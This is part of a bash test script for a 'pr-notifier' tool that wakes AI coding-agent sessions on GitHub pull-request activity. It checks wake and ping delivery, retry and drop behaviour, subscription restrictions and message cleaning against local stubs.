record '' "and that turn's agy gets its own mark only" "$(grep '^PR_NOTIFIER_AGY_TURN=agy-0000aaaa' "$STUB/agy.env.3")"
release 3
settled "$h" 3
out=$(bash "$cli" wake antigravity agy-00000000)
record 2 "wake to a handle the runner never issued: 2, the caller's mistake, never 1, which says held" "$?"
record yes 'failed: <why>' "$([[ $out == 'failed: '* ]] && echo yes || echo no)"

# A wake that fails is held, and wake says so.
: >"$STUB/agy.unknown"
out=$(bash "$cli" wake antigravity "$h")
record 1 'wake to a conversation agy no longer has: 1' "$?"
record yes "failed: the harness, with its reason ($out)" "$([[ $out == 'failed: wake-failed (antigravity) rc=1: '*'not found'* ]] && echo yes || echo no)"
record 1 'held, to retry after a backoff' "$(jq --arg k "antigravity:$h" '.pending[$k].events | length' "$PR_NOTIFIER_HOME/state.json")"
woke "$h" 4
record 'failed|delivered|1' "the failed turn's runner still wakes the spawner, and the held wake waits out its backoff" \
	"$(rec "$h" '"\(.last.result)|\(.last.spawner_wake)"')|$(jq --arg k "antigravity:$h" '.pending[$k].events | length' "$PR_NOTIFIER_HOME/state.json")"
rm -f "$STUB/agy.unknown"

# A session whose launch directory is gone is dropped, and wake says so.
jq --arg k "antigravity:$h" '.pending[$k] |= del(.next_wake_at)' "$PR_NOTIFIER_HOME/state.json" >"$tmp/st" &&
	mv "$tmp/st" "$PR_NOTIFIER_HOME/state.json"
mv "$ws" "$ws.moved"
out=$(bash "$cli" wake antigravity "$h")
record "69|failed: dropped (gone): it can't be woken, so its records went" 'wake to a session whose launch directory is gone: 69, its own code' "$?|$out"
record null 'its held events go with it' "$(jq -c --arg k "antigravity:$h" '.pending[$k]' "$PR_NOTIFIER_HOME/state.json")"
mv "$ws.moved" "$ws"

# Inside a turn, the notifier calls the allow list lets through name the
# turn's own session only.
out=$(PR_NOTIFIER_AGY_TURN=$h bash "$cli" subscribe o/r#7 --session "$SID" 2>&1)
record "1|yes" "inside a turn, subscribing another session (its spawner's, say): refused" \
	"$?|$([[ $out == *'only its own session'* ]] && echo yes || echo no)"
record 1 'and so is unsubscribing one' "$(PR_NOTIFIER_AGY_TURN=$h bash "$cli" unsubscribe o/r#7 --session "$SID" >/dev/null 2>&1; echo $?)"
PR_NOTIFIER_AGY_TURN=$h bash "$cli" subscribe o/r#7 --harness antigravity --session "$h" >/dev/null 2>&1
record "0|antigravity:$h" 'its own session: accepted' "$?|$(jq -r '.subscriptions[] | select(.pr == "o/r#7") | .session_id' "$PR_NOTIFIER_HOME/registry.json")"

# --- ping, end to end (#392's message edge) --------------------------------------------

# A child's ping from inside its turn: the runner notes it on the turn and
# keeps its text, and the notifier delivers it to the spawner, here a
# stopped background session, so a resume quoting it. The turn-end wake
# then says which pings the turn sent and the newest one.
reset
unset PR_NOTIFIER_CLI
jq -n --arg s "$SID" --arg cwd "$ws" '[{id: $s[0:8], sessionId: $s, name: "spawner", cwd: $cwd, kind: "background", state: "done"}]' \
	>"$STUB/agents.json"
h=$(printf 'first prompt' | CLAUDE_CODE_SESSION_ID=$SID bash "$cli" antigravity launch --dir "$ws" --spawner "$SID" 2>"$tmp/launch.err")
started 1
out=$(printf 'Pushed abc123.\nCI is running.' | PR_NOTIFIER_AGY_TURN=$h bash "$cli" ping pushed)
record "0|delivered" 'ping from inside a turn, to a stopped spawner: delivered (0)' "$?|$out"
record yes 'under the ping header' "$(head -n 1 "$STUB/prompt.1" | grep -q '^pr-notifier wake v1: a session you spawned sent you a ping\. This message carries that session' && echo yes || echo no)"
record "ping session=antigravity:$h kind=pushed at=|  > Pushed abc123.|  > CI is running." 'its line, then its text quoted' \
	"$(sed -n '2,$p' "$STUB/prompt.1" | sed 's/ at=[0-9TZ:-]*$/ at=/' | paste -sd'|' -)"
out=$(printf 'Done: \033[31mall green\033[0m, \nPR ready.' | PR_NOTIFIER_AGY_TURN=$h bash "$cli" ping done)
record "0|delivered" 'a second ping in the same turn: delivered' "$?|$out"
record '["pushed","done"]|done|1|Done: [31mall green[0m,\nPR ready.' "noted on the turn, as the newest ping, and its text kept cleaned (no control character)" \
	"$(rec "$h" -c '.turn.pings')|$(rec "$h" '.last_ping.kind')|$(rec "$h" '.last_ping.n')|$(rec "$h" '.pings[-1].text' | jq -Rsr 'rtrimstr("\n") | gsub("\n"; "\\n")')"
t=$(rec "$h" '.pings[-1].text')
printf '%s' "$t" | bash "$runner" ping "$h" done >/dev/null
record '["pushed","done"]|2' 'the same ping again in the same turn (a resend after a 73): noted once' \
	"$(rec "$h" -c '.turn.pings')|$(rec "$h" '.pings | length')"
record 2 'status shows the pings, each with its kind, time and text' \
	"$(bash "$cli" antigravity status "$h" | jq '[.pings[] | select(.kind and .at and .text)] | length')"
record yes 'and the log names the kind, never the text' \
	"$(grep -q "ping n=1 kind=done" "$state/$h/runner.log" && ! grep -q 'all green' "$state/$h/runner.log" "$PR_NOTIFIER_HOME/notifier.log" && echo yes || echo no)"
release 1
settled "$h" 1
record yes 'the turn-end wake: pinged= lists the turn'"'"'s pings, last_ping= the newest' \
	"$(grep -q "^turn-ended session=antigravity:$h result=ok pinged=pushed,done last_ping=done last_ping_at=[0-9TZ:-]* at=" "$STUB/prompt.3" && echo yes || echo no)"
out=$(printf 'late' | PR_NOTIFIER_AGY_TURN=$h bash "$cli" ping done)
record "2|failed: $h has no turn running" 'a ping with no turn running: 2, nothing queued' "$?|$out"
bash "$cli" wake antigravity "$h" </dev/null >/dev/null
release 2
settled "$h" 2
record yes "a later turn with no ping: pinged=none, and last_ping still the newest ever" \
	"$(grep -q "^turn-ended session=antigravity:$h result=ok pinged=none last_ping=done last_ping_at=[0-9TZ:-]* at=" "$STUB/prompt.4" && echo yes || echo no)"
# What a ping refuses, before anything is queued.
record "2|failed: ping runs only inside an Antigravity turn, which names the session that sends it" 'ping outside a turn: 2' \
	"$(out=$(printf x | bash "$cli" ping done); echo "$?|$out")"
record 2 'a kind that is no ping word: 2' "$(printf x | PR_NOTIFIER_AGY_TURN=$h bash "$cli" ping finished >/dev/null; echo $?)"
record "2|failed: ping needs its text on stdin (a redirect from a file, or a quoted heredoc)" 'no text: 2' \
	"$(out=$(PR_NOTIFIER_AGY_TURN=$h bash "$cli" ping done </dev/null); echo "$?|$out")"
record 2 'only white space: 2' "$(printf ' \n\t\n' | PR_NOTIFIER_AGY_TURN=$h bash "$cli" ping done >/dev/null; echo $?)"
record 2 'a mark naming no session: 2' "$(printf x | PR_NOTIFIER_AGY_TURN=agy-00000000 bash "$cli" ping done >/dev/null; echo $?)"
record "2|failed: its text is over 16 KiB" 'text over 16 KiB: 2' \
	"$(out=$(head -c 16385 /dev/zero | tr '\0' a | PR_NOTIFIER_AGY_TURN=$h bash "$cli" ping done); echo "$?|$out")"
# A child with no spawner recorded: 69, and the kind is still noted.
n0=$(turns)
printf 'wake' | bash "$cli" wake antigravity "$h" >/dev/null
started "$((n0 + 1))"
jq '.spawner = null' "$state/$h/record.json" >"$tmp/rec" && mv "$tmp/rec" "$state/$h/record.json"
out=$(printf 'Blocked: no spawner.' | PR_NOTIFIER_AGY_TURN=$h bash "$cli" ping blocked)
record "69|yes|blocked" 'a ping with no spawner recorded: 69, its kind noted on the turn' \
	"$?|$([[ $out == "failed: no spawner recorded for $h"* ]] && echo yes || echo no)|$(rec "$h" -c '.turn.pings | join(",")')"
# A record the runner can't read: the notifier couldn't queue it (73).
cp "$state/$h/record.json" "$tmp/rec.keep"
echo 'not json' >"$state/$h/record.json"
out=$(printf 'x' | PR_NOTIFIER_AGY_TURN=$h bash "$cli" ping done)
record "73|yes" "a launch record the runner can't read: 73 (not queued), never 1" "$?|$([[ $out == 'failed: not queued: '* ]] && echo yes || echo no)"
cp "$tmp/rec.keep" "$state/$h/record.json"
jq --arg s "$SID" '.spawner = {session_id: $s, config_dir: null, path: null}' "$state/$h/record.json" >"$tmp/rec" && mv "$tmp/rec" "$state/$h/record.json"
# A spawner its root no longer lists: held and retried (1).
echo '[]' >"$STUB/agents.json"
out=$(printf 'Done, again.' | PR_NOTIFIER_AGY_TURN=$h bash "$cli" ping done)
record "1|yes|1" 'a ping to a spawner its root no longer lists: 1, held' \
	"$?|$([[ $out == 'failed: no claude agents row'* ]] && echo yes || echo no)|$(jq --arg s "$SID" '[.pending[$s].events[] | select(.kind == "ping")] | length' "$PR_NOTIFIER_HOME/state.json")"
release "$((n0 + 1))"
settled "$h" "$((n0 + 1))"

# A subscribed session with no spawner alive (#398): its PR's activity, held
# while a turn runs, is its next turn once that turn ends, through the check
# its runner runs. (gh fails every read here, so the event is put in the
# state as a check that read the PR would have queued it.)
held_comment() { # held_comment <handle> <comment id>
	[ -f "$PR_NOTIFIER_HOME/state.json" ] || echo '{}' >"$PR_NOTIFIER_HOME/state.json"
	jq --arg k "antigravity:$1" --argjson id "$2" '.pending[$k] = {first_at: 1, events: [{kind: "comment", key: "comment:\($id)",
		pr: "o/r#7", at: "2026-11-01T00:00:00Z", url: "https://github.com/o/r/pull/7#issuecomment-\($id)",
		pr_url: "https://github.com/o/r/pull/7", pr_state: "open", details: {by: "mari", type: "User", at: "2026-11-01T00:00:00Z"}}]}' \
		"$PR_NOTIFIER_HOME/state.json" >"$tmp/st" && mv "$tmp/st" "$PR_NOTIFIER_HOME/state.json"
}
reset
echo '[]' >"$STUB/agents.json"
h=$(printf 'first prompt' | bash "$cli" antigravity launch --dir "$ws" 2>"$tmp/launch.err")
mkdir -p "$ws/wt"
PR_NOTIFIER_AGY_TURN=$h bash "$cli" subscribe o/r#7 --harness antigravity --session "$h" --dir "$ws/wt" >/dev/null 2>&1
record "0|null|$ws/wt" 'launched with no spawner; inside its turn it subscribes itself, with its worktree' \
	"$?|$(rec "$h" '.spawner')|$(jq -r '.subscriptions[0].dir' "$PR_NOTIFIER_HOME/registry.json")"
held_comment "$h" 101
bash "$cli" check 2>/dev/null
record "busy (antigravity)|yes" 'a check while its turn runs: held, and the runner told a wake came' \
	"$(jq -r --arg k "antigravity:$h" '.pending[$k].last_hold' "$PR_NOTIFIER_HOME/state.json")|$([ -f "$state/$h/pending" ] && echo yes || echo no)"
release 1
started 2
woke "$h" 1
record "none|yes" "the turn ends: no spawner to wake, and the runner's check delivers the held wake as the next turn" \
	"$(rec "$h" '.last.spawner_wake')|$(head -n 1 "$STUB/agy.prompt.2" | grep -q '^pr-notifier wake v1: GitHub activity on PRs this session subscribed to\.' && echo yes || echo no)"
record yes 'the PR block and the owner comment, as a Claude session gets them' \
	"$(grep -q '^- comment https://github.com/o/r/pull/7#issuecomment-101 by=mari type=User ' "$STUB/agy.prompt.2" && echo yes || echo no)"
record "null|$ws/wt" 'its events go, and its subscription stays' \
	"$(jq -c --arg k "antigravity:$h" '.pending[$k]' "$PR_NOTIFIER_HOME/state.json")|$(jq -r '.subscriptions[0].dir' "$PR_NOTIFIER_HOME/registry.json")"
release 2
settled "$h" 2
# Its worktree removed: held a minute, then the subscription goes, and no
# turn ever starts.
rmdir "$ws/wt"
held_comment "$h" 102
bash "$cli" check 2>/dev/null
record "2|1" 'its worktree missing: held, no turn' "$(turns)|$(jq '.subscriptions | length' "$PR_NOTIFIER_HOME/registry.json")"
PR_NOTIFIER_NOW=$(($(date -u +%s) + 120)) bash "$cli" check 2>/dev/null
record "2|0|null" 'gone for a minute: no turn, no subscription, nothing held' \
	"$(turns)|$(jq '.subscriptions | length' "$PR_NOTIFIER_HOME/registry.json")|$(jq -c --arg k "antigravity:$h" '.pending[$k]' "$PR_NOTIFIER_HOME/state.json")"

printf '%d passed, %d failed\n' "$pass" "$fail"
[ "$fail" -eq 0 ]
